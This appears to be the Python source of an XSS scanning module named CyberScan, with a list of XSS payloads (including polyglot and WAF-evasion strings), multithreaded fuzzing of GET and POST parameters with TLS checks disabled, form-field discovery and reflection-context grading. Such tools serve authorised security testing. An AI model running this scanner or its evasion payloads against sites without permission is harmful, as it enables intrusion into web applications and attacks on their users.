"""
XSS Scanner — CyberScan
Parallel, context-aware reflected XSS detection.
Supports GET params, POST forms, and auto-discovery from URL.
"""

import requests
from requests.adapters import HTTPAdapter
import concurrent.futures
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse, parse_qs
import urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

_xss_session = requests.Session()
_xss_adapter = HTTPAdapter(pool_connections=300, pool_maxsize=300)
_xss_session.mount('http://', _xss_adapter)
_xss_session.mount('https://', _xss_adapter)

# ── Payload Matrix ────────────────────────────────────────────────────────────
XSS_PAYLOADS_ADVANCED = {
    "Basic": [
        "<script>alert('XSS')</script>",
        "\"><script>alert('XSS')</script>",
        "'><script>alert('XSS')</script>",
        "<script>alert(document.domain)</script>",
        "'><img src=x onerror=alert('XSS')>",
        "\" onmouseover=\"alert('XSS')",
        "' onmouseover='alert(1)",
    ],
    "Polyglot": [
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(1))//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(1)//>\\x3e",
        "\"><img/src/onerror=alert(1)>",
        "<!--<img src='--><img src=x onerror=alert(1)//''>",
        "';alert(1)//",
        "\";alert(1)//",
    ],
    "WAF_Evasion": [
        "<svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<select onfocus=alert(1) autofocus>",
        "<video><source onerror=alert(1)>",
        "<svg><script>alert&#40;1&#41;</script>",
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
        "<iframe srcdoc=\"<script>alert(1)</script>\">",
    ],
    "Attribute": [
        "\" autofocus onfocus=alert(1) x=\"",
        "' autofocus onfocus=alert(1) x='",
        "\"><svg onload=alert(1)>",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
    ],
    "DOM": [
        "#<img src=x onerror=alert(1)>",
        "#\"><img src=x onerror=alert(1)>",
        "#<script>alert(1)</script>",
    ],
}

# Flat list for backwards compat
XSS_PAYLOADS = [p for cat in XSS_PAYLOADS_ADVANCED.values() for p in cat]

_PAYLOAD_CATEGORY_MAP = {
    p: cat
    for cat, payloads in XSS_PAYLOADS_ADVANCED.items()
    for p in payloads
}

# Strings that MUST appear in response for a real reflection (not just in source)
_REFLECTED_MARKERS = [
    "alert(", "onerror=", "onload=", "onmouseover=", "onfocus=",
    "javascript:alert", "eval(atob(", "<script>", "<svg", "<img src=x",
    "<iframe", "<details", "<body onload", "<input autofocus",
    "<select onfocus", "<video><source", "srcdoc=",
]


# ── Context Analyser ──────────────────────────────────────────────────────────
def analyze_reflection_context(html: str, payload: str) -> str:
    """Determine where the payload appears in the response HTML."""
    if payload not in html:
        return "None"

    # Fast path: if any dangerous tag/event is present verbatim → raw injection
    payload_lower = payload.lower()
    dangerous_tags = ["<script", "<svg", "<img", "<iframe", "<body", "<details",
                      "<input", "<select", "<video", "javascript:alert", "eval(atob"]
    for tag in dangerous_tags:
        if tag in payload_lower:
            return "Raw HTML reflection — tags/events NOT encoded (High Risk)"

    # Parse and check attribute context
    try:
        soup = BeautifulSoup(html, "html.parser")
        for script in soup.find_all("script"):
            if payload in script.text:
                return "Reflected inside <script> block (High Risk)"
        for tag in soup.find_all(True):
            tag_str = str(tag)
            if payload in tag_str:
                for attr, value in tag.attrs.items():
                    val_str = " ".join(value) if isinstance(value, list) else str(value)
                    if payload in val_str:
                        return f"Reflected in <{tag.name}> {attr} attribute (Medium Risk)"
                # If the payload is in the raw tag tag_str but not fully within any single attribute value,
                # it means the quote broke out of the attribute definition!
                if "alert" in payload_lower or "on" in payload_lower or "<" in payload_lower:
                    return f"Reflected in <{tag.name}> tag with attribute breakout (High Risk)"
                return f"Reflected inside <{tag.name}> tag definition (Medium Risk)"
        for text in soup.find_all(string=True):
            if payload in text:
                return "Reflected in HTML text node (Medium Risk)"
    except Exception:
        pass

    if "alert(" in payload_lower or "<" in payload_lower or "on" in payload_lower:
        return "Reflected in response with potential execution context (High Risk)"
    return "Reflected (encoding may be partial)"


def _is_genuine_reflection(html: str, payload: str) -> bool:
    """
    True only if dangerous marker from payload appears in the raw response.
    Filters out cases where the payload is HTML-entity-escaped (e.g. &lt;script&gt;).
    """
    if payload not in html:
        return False
    # At least one dangerous marker must appear un-escaped
    payload_lower = payload.lower()
    for marker in _REFLECTED_MARKERS:
        if marker.lower() in payload_lower and marker.lower() in html.lower():
            return True
    # Fallback: if payload contains no known markers just check presence
    return True


# ── Core single-payload probe ────────────────────────────────────────────────
def _test_single(url, param_name, payload, method, target_params, proxies, headers):
    test_params = target_params.copy()
    test_params[param_name] = payload

    target_url = url
    try:
        if method == "POST":
            response = _xss_session.post(
                url, data=test_params,
                timeout=7, verify=False, proxies=proxies, headers=headers,
                allow_redirects=True,
            )
        else:
            parsed = urlparse(url)
            existing = dict(parse_qsl(parsed.query))
            existing.update(test_params)
            fuzz_query = urlencode(existing)
            target_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, fuzz_query, parsed.fragment
            ))
            response = _xss_session.get(
                target_url,
                timeout=7, verify=False, proxies=proxies, headers=headers,
                allow_redirects=True,
            )

        html = response.text

        # Only report if payload is genuinely un-escaped in response
        if not _is_genuine_reflection(html, payload):
            return None

        context = analyze_reflection_context(html, payload)
        if context == "None":
            return None

        severity = "HIGH" if "high risk" in context.lower() else "MEDIUM"

        return {
            "vulnerability_type": "Reflected XSS",
            "target_url": target_url,
            "parameter": param_name,
            "payload": payload,
            "method": method,
            "category": _PAYLOAD_CATEGORY_MAP.get(payload, "Unknown"),
            "context": context,
            "severity": severity,
            "status_code": response.status_code,
            "evidence": f"Payload reflected at: {context}",
        }
    except Exception:
        return None


# ── Advanced parallel scanner (individual XSS page) ─────────────────────────
def check_xss_advanced(
    url: str,
    method: str = "GET",
    params: dict = None,
    proxy: str = None,
    payload_category: str = "All",
    specific_param: str = None,
    max_workers: int = 200,
) -> list:
    """
    Full parallel XSS scanner. Auto-discovers params from URL if none provided.
    Returns all unique findings.
    """
    proxies = {"http": proxy, "https": proxy} if proxy else None
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 CyberScan/4.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    }

    # Build payload list
    if payload_category == "All":
        payloads_to_test = [p for cat in XSS_PAYLOADS_ADVANCED.values() for p in cat]
    else:
        payloads_to_test = XSS_PAYLOADS_ADVANCED.get(payload_category, XSS_PAYLOADS_ADVANCED["Basic"])

    # Resolve params — GET: from URL query string; POST: from params arg
    target_params: dict = {}
    if method.upper() == "GET":
        parsed = urlparse(url)
        target_params = dict(parse_qsl(parsed.query))
        if params:
            target_params.update(params)
    elif method.upper() == "POST" and params:
        target_params = params.copy()

    # If still empty, try fetching the page and extracting form fields
    if not target_params:
        target_params = _discover_params_from_page(url, proxies, headers)

    if not target_params:
        return [{"error": f"No injectable parameters found at {url}. Add ?param=value to the URL or supply POST body."}]

    params_to_fuzz = (
        [specific_param] if (specific_param and specific_param in target_params)
        else list(target_params.keys())
    )

    tasks = [
        (url, param, payload, method.upper(), target_params, proxies, headers)
        for param in params_to_fuzz
        for payload in payloads_to_test
    ]

    seen: set = set()
    results: list = []

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
        fmap = {ex.submit(_test_single, *t): t for t in tasks}
        for future in concurrent.futures.as_completed(fmap):
            try:
                res = future.result()
                if res:
                    key = (res["parameter"], res["category"])
                    if key not in seen:
                        seen.add(key)
                        results.append(res)
            except Exception:
                pass

    results.sort(key=lambda x: (0 if x["severity"] == "HIGH" else 1, x["parameter"]))
    return results


def _discover_params_from_page(url: str, proxies: dict, headers: dict) -> dict:
    """Fetch the page and extract form input names as injectable parameters."""
    try:
        r = _xss_session.get(url, timeout=6, verify=False, proxies=proxies, headers=headers)
        soup = BeautifulSoup(r.text, "html.parser")
        params = {}
        for form in soup.find_all("form"):
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name")
                if name and inp.get("type", "text") not in ("hidden", "submit", "button", "file", "checkbox", "radio"):
                    params[name] = inp.get("value", "test")
        return params
    except Exception:
        return {}


# ── Simple single-probe (used by vulnerability_scanner) ─────────────────────
def check_xss_single(url, parameter, payload, method="GET", base_params=None, proxies=None, extra_headers=None):
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 CyberScan/4.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }
    if extra_headers:
        headers.update(extra_headers)
    return _test_single(url, parameter, payload, method.upper(), base_params or {}, proxies, headers)
